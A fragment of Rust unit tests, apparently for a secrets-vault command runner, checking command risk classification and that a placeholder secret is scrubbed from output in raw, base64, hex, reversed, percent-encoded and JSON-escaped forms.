        let git_ok = vec!["git.exe".to_owned(), "status".to_owned()];
        assert!(validate_vault_exec_command(&git_ok).is_ok());
        assert_eq!(classify_vault_exec_risk(&git_ok), RiskLevel::Dangereux);
    }

    #[test]
    fn scrubs_raw_base64_hex_percent_upper_lower_json_and_reversed_with_zero_alloc_fast_path() {
        let secret = "S3cr3t+Tok/\"99!";
        let b64 = "UzNjcjN0K1Rvay8iOTkh";
        let hex = encode_lower(secret.as_bytes());
        let rev: String = secret.chars().rev().collect();
        let pct_up = "S3cr3t%2BTok%2F%2299%21";
        let pct_lo = "S3cr3t%2bTok%2f%2299%21";
        let json_esc = r#"S3cr3t+Tok\/\"99!"#;
        let leak = format!(
            "raw={secret} b64={b64} hex={hex} rev={rev} up={pct_up} lo={pct_lo} json={json_esc}"
        );

        let (cleaned, names) = scrub_secrets_from_bytes(leak.as_bytes(), &[("api_prod", secret)]);
        let cleaned_str = String::from_utf8_lossy(&cleaned);
        assert_eq!(names, vec!["api_prod".to_owned()]);
        for needle in [secret, b64, &hex, &rev, pct_up, pct_lo, json_esc] {
            assert!(!cleaned_str.contains(needle), "leaked: {needle}");
        }
        assert!(cleaned_str.contains("[MALO-SECRET-MASQUÉ:api_prod]"));

        // Zero-allocation fast path returns Cow::Borrowed when nothing matches.
        let clean_input = b"status=200 ok no secrets here";
        let (untouched, none) = scrub_secrets_from_bytes(clean_input, &[("api_prod", secret)]);
        assert!(matches!(untouched, Cow::Borrowed(_)));
        assert_eq!(none, Vec::<String>::new());
    }
}
